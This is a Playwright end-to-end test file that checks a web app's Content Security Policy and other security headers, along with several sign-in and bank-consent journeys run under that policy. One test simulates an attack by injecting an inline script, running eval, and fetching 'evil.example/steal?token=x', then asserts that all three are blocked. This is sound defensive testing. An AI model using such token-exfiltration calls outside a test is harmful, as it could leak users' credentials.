import { readFile } from 'node:fs/promises';
import { test, expect, type APIRequestContext, type Route } from './support/cspTest.js';
import { FULL_STACK, STACK } from './support/stack.js';
import { BackendApi, signInWithTokens, uniqueEmail } from './support/api.js';

// SEC-001. The e2e stack serves the production build with `vite preview`, which sends the
// headers of `dist/_headers` (what Cloudflare Pages sends). Every test of the suite fails on a
// CSP violation (support/cspTest.ts); the journeys below are the ones no other spec walks.
test.skip(!FULL_STACK, 'needs the e2e stack (TEST_ENV=e2e)');

const HEADERS_FILE = new URL('../dist/_headers', import.meta.url);
const API_ORIGIN = new URL(STACK.apiUrl).origin;
const GOOGLE_GSI = 'https://accounts.google.com/gsi/';
const MOCK_BANK_ORIGIN = 'https://mock.gocardless.test';
const CORS = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' };

/** GET /auth/google/config and POST /auth/google/nonce of an API with Google sign-in on. */
async function answerGoogleChallenge(route: Route): Promise<void> {
  if (route.request().method() === 'OPTIONS') {
    await route.fulfill({ status: 204, headers: CORS });

    return;
  }
  const body = route.request().url().endsWith('/config')
    ? { enabled: true, clientId: '000000000000-e2e.apps.googleusercontent.com' }
    : { nonce: 'e2e-nonce-0123456789abcdef' };
  await route.fulfill({
    status: 200,
    headers: CORS,
    contentType: 'application/json',
    body: JSON.stringify(body),
  });
}

/** The `/*` block of a Cloudflare Pages `_headers` file as lower-case name and value pairs. */
async function readPagesHeaders(): Promise<Array<[string, string]>> {
  const lines = (await readFile(HEADERS_FILE, 'utf8')).split('\n');
  expect(lines[0]).toBe('/*');

  return lines
    .slice(1)
    .filter((line) => line.trim() !== '')
    .map((line): [string, string] => {
      const separator = line.indexOf(':');

      return [line.slice(0, separator).trim().toLowerCase(), line.slice(separator + 1).trim()];
    });
}

function directives(csp: string): Map<string, string[]> {
  return new Map(
    csp.split(';').map((part): [string, string[]] => {
      const [name = '', ...sources] = part.trim().split(/\s+/);

      return [name, sources];
    }),
  );
}

async function googleReachable(request: APIRequestContext): Promise<boolean> {
  try {
    return (await request.get(`${GOOGLE_GSI}client`, { timeout: 10_000 })).ok();
  } catch {
    return false;
  }
}

test.describe('security headers of the served build', () => {
  test('sends the headers of dist/_headers on pages, deep links and assets', async ({
    request,
  }) => {
    const expected = await readPagesHeaders();
    expect(expected.map(([name]) => name)).toEqual([
      'content-security-policy',
      'x-frame-options',
      'x-content-type-options',
      'referrer-policy',
      'permissions-policy',
    ]);

    for (const path of ['/', '/login', '/bank/consent/callback', '/theme-boot.js']) {
      const response = await request.get(`${STACK.webUrl}${path}`);
      expect(response.status(), path).toBe(200);
      for (const [name, value] of expected) {
        expect(response.headers()[name], `${name} on ${path}`).toBe(value);
      }
    }
  });

  test('keeps the policy strict: no inline or eval scripts, calls only to the API and Google', async ({
    request,
  }) => {
    const headers = (await request.get(`${STACK.webUrl}/login`)).headers();
    const csp = directives(headers['content-security-policy'] ?? '');

    expect(csp.get('default-src')).toEqual(["'self'"]);
    expect(csp.get('script-src')).toEqual(["'self'", GOOGLE_GSI]);
    expect(csp.get('connect-src')).toEqual(["'self'", API_ORIGIN, GOOGLE_GSI]);
    expect(csp.get('frame-src')).toEqual([GOOGLE_GSI]);
    expect(csp.get('frame-ancestors')).toEqual(["'none'"]);
    expect(csp.get('object-src')).toEqual(["'none'"]);
    expect(csp.get('base-uri')).toEqual(["'self'"]);
    expect(csp.get('form-action')).toEqual(["'self'"]);
    expect(headers['x-content-type-options']).toBe('nosniff');
    expect(headers['referrer-policy']).toBe('strict-origin-when-cross-origin');
    expect(headers['permissions-policy']).toContain('camera=()');
  });
});

test.describe('the policy is enforced', () => {
  test.use({ allowCspViolations: true });

  test('blocks an injected inline script, eval and a call to a foreign origin, and reports each', async ({
    page,
    cspViolations,
  }) => {
    await page.goto('/login');
    await expect(page.getByRole('button', { name: 'Log in' })).toBeVisible();
    // The app itself is clean up to here: whatever is recorded next comes from the attack.
    expect(cspViolations).toEqual([]);

    const outcome = await page.evaluate(async () => {
      const script = document.createElement('script');
      script.textContent = 'window.__pbInjected = true;';
      document.head.appendChild(script);
      // A string timer is eval: the policy has no 'unsafe-eval', so it must never run.
      setTimeout('window.__pbEvaluated = true;', 0);
      const fetchBlocked = await fetch('https://evil.example/steal?token=x').then(
        () => false,
        () => true,
      );

      await new Promise((resolve) => setTimeout(resolve, 100));

      return {
        injected: Reflect.get(window, '__pbInjected') === true,
        evaluated: Reflect.get(window, '__pbEvaluated') === true,
        fetchBlocked,
      };
    });

    expect(outcome).toEqual({
      injected: false,
      evaluated: false,
      fetchBlocked: true,
    });
    await expect
      .poll(() => cspViolations.map((violation) => violation.directive).sort())
      .toEqual(['connect-src', 'script-src', 'script-src-elem']);
    expect(cspViolations.find((v) => v.directive === 'connect-src')?.blockedUri).toContain(
      'evil.example',
    );
  });
});

test.describe('journeys under the production policy', () => {
  test('signs in with an emailed magic link', async ({ page, request }) => {
    const api = new BackendApi(request);
    const email = uniqueEmail('csp-magic');
    await api.register(email);

    await page.goto('/auth/magic-link');
    await page.getByLabel('Email').fill(email);
    await page.getByRole('button', { name: 'Send sign-in link' }).click();
    await expect(page.getByText('Check your email — we sent you a sign-in link.')).toBeVisible();

    const token = await api.magicLinkToken(email);
    await page.goto(`/auth/magic-link?token=${token}`);

    await expect(page).toHaveURL(/\/dashboard$/);
    expect(await page.evaluate(() => localStorage.getItem('pb_access_token'))).not.toBeNull();
  });

  test('loads the Polish messages and the self-hosted font', async ({ page }) => {
    await page.addInitScript(() => {
      localStorage.setItem('pb_locale', 'pl');
    });
    const fontResponse = page.waitForResponse((response) => /\.woff2$/.test(response.url()));
    await page.goto('/login');

    await expect(page.getByRole('button', { name: 'Zaloguj się' })).toBeVisible();
    const font = await fontResponse;
    expect(font.status()).toBe(200);
    expect(new URL(font.url()).origin).toBe(new URL(STACK.webUrl).origin);
    expect(
      await page.evaluate(async () => {
        await document.fonts.ready;

        return Array.from(document.fonts).some((face) => face.status === 'loaded');
      }),
    ).toBe(true);
  });

  test('leaves for the bank consent page and comes back to a working app', async ({
    page,
    request,
  }) => {
    const api = new BackendApi(request);
    const tokens = await api.register(uniqueEmail('csp-bank'));
    // Connecting a bank needs two-factor sign-in on the account.
    await api.enrollTotp(tokens.accessToken);
    await signInWithTokens(page, tokens);
    // The mock connector (BANK_MOCK_ENABLED) hands out a consent URL on a host that does not
    // exist: answer it here, the way the bank's own page would.
    await page.route(`${MOCK_BANK_ORIGIN}/**`, (route) =>
      route.fulfill({ status: 200, contentType: 'text/html', body: '<h1>Mock bank consent</h1>' }),
    );

    await page.goto('/bank-connections/new');
    await page.getByRole('button', { name: 'PKO BP' }).click();
    await page.getByRole('button', { name: 'Next' }).click();
    await page.getByRole('button', { name: 'Continue to your bank' }).click();

    await expect(page).toHaveURL(
      (url) =>
        url.origin === MOCK_BANK_ORIGIN &&
        url.pathname === '/consent' &&
        url.searchParams.has('ref'),
    );
    await expect(page.getByRole('heading', { name: 'Mock bank consent' })).toBeVisible();
    const redirect = new URL(page.url()).searchParams.get('redirect');
    expect(redirect).toBe(`${STACK.webUrl}/bank/consent/callback`);

    await page.goto('/bank-connections');
    await expect(page).toHaveURL(/\/bank-connections$/);
    await expect(page.getByRole('main')).toBeVisible();
  });

  // Loads the real Google Identity Services script (network): the stub would prove nothing
  // about what Google's code needs from the policy. The API of the e2e stack has no Google
  // client id, so its two Google answers are given here; Google refuses the unknown client id
  // inside its own frame, after the policy has let the script, stylesheet and frame through.
  test('renders the real Google sign-in button', async ({ page, request }) => {
    // The probe runs in Node, outside the page and its policy: it only tells a network without
    // Google apart from a policy that blocks Google.
    test.skip(!(await googleReachable(request)), 'accounts.google.com is not reachable');
    await page.route(`${STACK.apiUrl}/auth/google/**`, answerGoogleChallenge);
    const script = page.waitForResponse(`${GOOGLE_GSI}client`);
    const style = page.waitForResponse(`${GOOGLE_GSI}style`);
    const frame = page.waitForRequest((request) => request.url().startsWith(`${GOOGLE_GSI}button`));

    await page.goto('/login');

    expect((await script).status()).toBe(200);
    expect((await style).status()).toBe(200);
    expect((await frame).frame().parentFrame()).toBe(page.mainFrame());
    const slot = page.getByTestId('google-signin');
    await expect(slot.getByRole('button')).toBeVisible();
    await expect
      .poll(async () => (await slot.locator('iframe').getAttribute('src')) ?? '')
      .toContain(`${GOOGLE_GSI}button?`);
    const frameUrl = new URL((await slot.locator('iframe').getAttribute('src')) ?? '');
    expect(`${frameUrl.origin}${frameUrl.pathname}`).toBe(`${GOOGLE_GSI}button`);
    // Password login still works on the same page.
    await expect(page.getByRole('button', { name: 'Log in' })).toBeEnabled();
  });
});
